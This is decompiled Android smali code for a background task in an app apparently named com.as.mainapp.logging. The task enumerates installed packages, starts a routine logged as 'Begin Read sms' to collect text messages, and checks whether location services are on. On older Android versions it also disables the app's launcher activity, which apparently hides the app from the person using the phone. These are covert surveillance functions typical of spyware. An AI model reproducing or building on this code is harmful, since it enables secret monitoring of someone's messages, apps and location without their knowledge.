.class public Le0/a;
.super Ljava/lang/Object;
.source "SourceFile"

# interfaces
.implements Ljava/lang/Runnable;


# direct methods
.method public constructor <init>()V
    .locals 0

    .line 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    .line 2
    .line 3
    .line 4
    return-void
.end method


# virtual methods
.method public run()V
    .locals 7

    .line 1
    invoke-static {}, Lcom/as/mainapp/logging/MyApplication;->b()Lcom/as/mainapp/logging/MyApplication;

    .line 2
    .line 3
    .line 4
    move-result-object v0

    .line 5
    :try_start_0
    new-instance v1, Lb0/b;

    .line 6
    .line 7
    invoke-direct {v1, v0}, Lb0/b;-><init>(Landroid/content/Context;)V

    .line 8
    .line 9
    .line 10
    invoke-virtual {v1}, Lb0/b;->c()Ljava/util/Vector;

    .line 11
    .line 12
    .line 13
    move-result-object v2

    .line 14
    invoke-virtual {v1, v2}, Lb0/b;->a(Ljava/util/Vector;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 15
    .line 16
    .line 17
    goto :goto_0

    .line 18
    :catch_0
    move-exception v1

    .line 19
    invoke-static {}, Lj1/k;->f()Z

    .line 20
    .line 21
    .line 22
    move-result v2

    .line 23
    if-eqz v2, :cond_0

    .line 24
    .line 25
    invoke-virtual {v1}, Ljava/lang/Throwable;->printStackTrace()V

    .line 26
    .line 27
    .line 28
    :cond_0
    :goto_0
    const/4 v1, 0x2

    .line 29
    const/4 v2, 0x0

    .line 30
    const/4 v3, 0x1

    .line 31
    :try_start_1
    sget-object v4, Lw/f;->j:Ljava/util/List;

    .line 32
    .line 33
    if-eqz v4, :cond_1

    .line 34
    .line 35
    sget-object v4, Lw/f;->j:Ljava/util/List;

    .line 36
    .line 37
    invoke-interface {v4}, Ljava/util/List;->isEmpty()Z

    .line 38
    .line 39
    .line 40
    move-result v4

    .line 41
    if-eqz v4, :cond_2

    .line 42
    .line 43
    goto :goto_1

    .line 44
    :catch_1
    move-exception v4

    .line 45
    goto :goto_2

    .line 46
    :cond_1
    :goto_1
    invoke-virtual {v0}, Landroid/content/Context;->getPackageManager()Landroid/content/pm/PackageManager;

    .line 47
    .line 48
    .line 49
    move-result-object v4

    .line 50
    invoke-virtual {v4, v2}, Landroid/content/pm/PackageManager;->getInstalledPackages(I)Ljava/util/List;

    .line 51
    .line 52
    .line 53
    move-result-object v4

    .line 54
    sput-object v4, Lw/f;->j:Ljava/util/List;

    .line 55
    .line 56
    invoke-static {v3, v0}, Lw/g;->f(ILandroid/content/Context;)V

    .line 57
    .line 58
    .line 59
    invoke-static {v1, v0}, Lw/g;->f(ILandroid/content/Context;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1

    .line 60
    .line 61
    .line 62
    goto :goto_3

    .line 63
    :goto_2
    invoke-virtual {v4}, Ljava/lang/Throwable;->printStackTrace()V

    .line 64
    .line 65
    .line 66
    :cond_2
    :goto_3
    :try_start_2
    invoke-static {}, Lj1/k;->f()Z

    .line 67
    .line 68
    .line 69
    move-result v4

    .line 70
    if-eqz v4, :cond_3

    .line 71
    .line 72
    const-string v4, "Message_Traverse"

    .line 73
    .line 74
    const-string v5, "Begin Read sms"

    .line 75
    .line 76
    const-string v6, "Message_Traverse.txt"

    .line 77
    .line 78
    invoke-static {v0, v4, v5, v6}, Lj1/k;->g(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 79
    .line 80
    .line 81
    goto :goto_4

    .line 82
    :catch_2
    move-exception v4

    .line 83
    goto :goto_5

    .line 84
    :cond_3
    :goto_4
    new-instance v4, Lc0/a;

    .line 85
    .line 86
    invoke-direct {v4, v0}, Lc0/a;-><init>(Landroid/content/Context;)V

    .line 87
    .line 88
    .line 89
    invoke-virtual {v4, v0}, Lc0/a;->b(Landroid/content/Context;)Ljava/util/Vector;

    .line 90
    .line 91
    .line 92
    move-result-object v5

    .line 93
    invoke-virtual {v4, v5}, Lc0/a;->a(Ljava/util/Vector;)V
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_2

    .line 94
    .line 95
    .line 96
    goto :goto_6

    .line 97
    :goto_5
    invoke-static {}, Lj1/k;->f()Z

    .line 98
    .line 99
    .line 100
    move-result v5

    .line 101
    if-eqz v5, :cond_4

    .line 102
    .line 103
    invoke-virtual {v4}, Ljava/lang/Throwable;->printStackTrace()V

    .line 104
    .line 105
    .line 106
    :cond_4
    :goto_6
    invoke-virtual {v0}, Landroid/content/Context;->getApplicationContext()Landroid/content/Context;

    .line 107
    .line 108
    .line 109
    move-result-object v4

    .line 110
    invoke-static {v4}, Ln1/f;->z0(Landroid/content/Context;)Z

    .line 111
    .line 112
    .line 113
    invoke-static {}, Ln1/g;->y()Z

    .line 114
    .line 115
    .line 116
    move-result v4

    .line 117
    if-eqz v4, :cond_5

    .line 118
    .line 119
    const-wide/16 v4, 0x8

    .line 120
    .line 121
    invoke-static {v4, v5}, Ln1/f;->T0(J)V

    .line 122
    .line 123
    .line 124
    :cond_5
    sget v4, Landroid/os/Build$VERSION;->SDK_INT:I

    .line 125
    .line 126
    const/16 v5, 0x1d

    .line 127
    .line 128
    if-ge v4, v5, :cond_6

    .line 129
    .line 130
    :try_start_3
    sget-boolean v4, Lw/a;->h:Z

    .line 131
    .line 132
    if-nez v4, :cond_6

    .line 133
    .line 134
    invoke-virtual {v0}, Landroid/content/Context;->getPackageManager()Landroid/content/pm/PackageManager;

    .line 135
    .line 136
    .line 137
    move-result-object v4

    .line 138
    new-instance v5, Landroid/content/ComponentName;

    .line 139
    .line 140
    const-class v6, Lcom/as/mainapp/Activity/SplashScreen;

    .line 141
    .line 142
    invoke-direct {v5, v0, v6}, Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 143
    .line 144
    .line 145
    invoke-virtual {v4, v5, v1, v3}, Landroid/content/pm/PackageManager;->setComponentEnabledSetting(Landroid/content/ComponentName;II)V
    :try_end_3
    .catch Ljava/lang/Exception; {:try_start_3 .. :try_end_3} :catch_3

    .line 146
    .line 147
    .line 148
    goto :goto_7

    .line 149
    :catch_3
    move-exception v1

    .line 150
    invoke-static {}, Lj1/k;->f()Z

    .line 151
    .line 152
    .line 153
    move-result v4

    .line 154
    if-eqz v4, :cond_6

    .line 155
    .line 156
    invoke-virtual {v1}, Ljava/lang/Throwable;->printStackTrace()V

    .line 157
    .line 158
    .line 159
    :cond_6
    :goto_7
    invoke-static {v0}, Ln1/g;->n0(Landroid/content/Context;)Z

    .line 160
    .line 161
    .line 162
    invoke-static {}, Lj1/k;->f()Z

    .line 163
    .line 164
    .line 165
    move-result v1

    .line 166
    if-eqz v1, :cond_7

    .line 167
    .line 168
    new-instance v1, Ljava/lang/StringBuilder;

    .line 169
    .line 170
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 171
    .line 172
    .line 173
    const-string v4, " "

    .line 174
    .line 175
    invoke-virtual {v1, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 176
    .line 177
    .line 178
    invoke-static {}, Ln1/g;->b0()Ljava/lang/String;

    .line 179
    .line 180
    .line 181
    move-result-object v4

    .line 182
    invoke-virtual {v1, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 183
    .line 184
    .line 185
    :cond_7
    const-string v1, "location"

    .line 186
    .line 187
    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    .line 188
    .line 189
    .line 190
    move-result-object v1

    .line 191
    check-cast v1, Landroid/location/LocationManager;

    .line 192
    .line 193
    const-string v4, "gps"

    .line 194
    .line 195
    invoke-virtual {v1, v4}, Landroid/location/LocationManager;->isProviderEnabled(Ljava/lang/String;)Z

    .line 196
    .line 197
    .line 198
    move-result v4

    .line 199
    if-nez v4, :cond_8

    .line 200
    .line 201
    const-string v4, "network"

    .line 202
    .line 203
    invoke-virtual {v1, v4}, Landroid/location/LocationManager;->isProviderEnabled(Ljava/lang/String;)Z

    .line 204
    .line 205
    .line 206
    move-result v1

    .line 207
    if-eqz v1, :cond_9

    .line 208
    .line 209
    :cond_8
    const/4 v2, 0x1

    .line 210
    :cond_9
    invoke-static {}, Lj1/k;->f()Z

    .line 211
    .line 212
    .line 213
    move-result v1

    .line 214
    if-eqz v1, :cond_a

    .line 215
    .line 216
    new-instance v1, Ljava/lang/StringBuilder;

    .line 217
    .line 218
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 219
    .line 220
    .line 221
    const-string v4, "GpsHandler_flag "

    .line 222
    .line 223
    invoke-virtual {v1, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 224
    .line 225
    .line 226
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    .line 227
    .line 228
    .line 229
    :cond_a
    if-eqz v2, :cond_b

    .line 230
    .line 231
    sput-boolean v3, Ln1/g;->b:Z

    .line 232
    .line 233
    new-instance v1, Landroid/content/Intent;

    .line 234
    .line 235
    const-string v2, "com.as.mainapp.logging.Updater"

    .line 236
    .line 237
    invoke-direct {v1, v2}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 238
    .line 239
    .line 240
    const-string v2, "code"

    .line 241
    .line 242
    const/16 v3, 0x312

    .line 243
    .line 244
    invoke-virtual {v1, v2, v3}, Landroid/content/Intent;->putExtra(Ljava/lang/String;I)Landroid/content/Intent;

    .line 245
    .line 246
    .line 247
    invoke-virtual {v0, v1}, Landroid/content/Context;->sendBroadcast(Landroid/content/Intent;)V

    .line 248
    .line 249
    .line 250
    :cond_b
    invoke-static {}, Ln1/g;->b0()Ljava/lang/String;

    .line 251
    .line 252
    .line 253
    move-result-object v1

    .line 254
    invoke-static {v0, v1}, Lw/a;->g(Landroid/content/Context;Ljava/lang/String;)V

    .line 255
    .line 256
    .line 257
    sget-object v1, Ll/c;->I:Ljava/lang/String;

    .line 258
    .line 259
    invoke-static {v0, v1}, Lt/o;->b(Landroid/content/Context;Ljava/lang/String;)V

    .line 260
    .line 261
    .line 262
    return-void
.end method
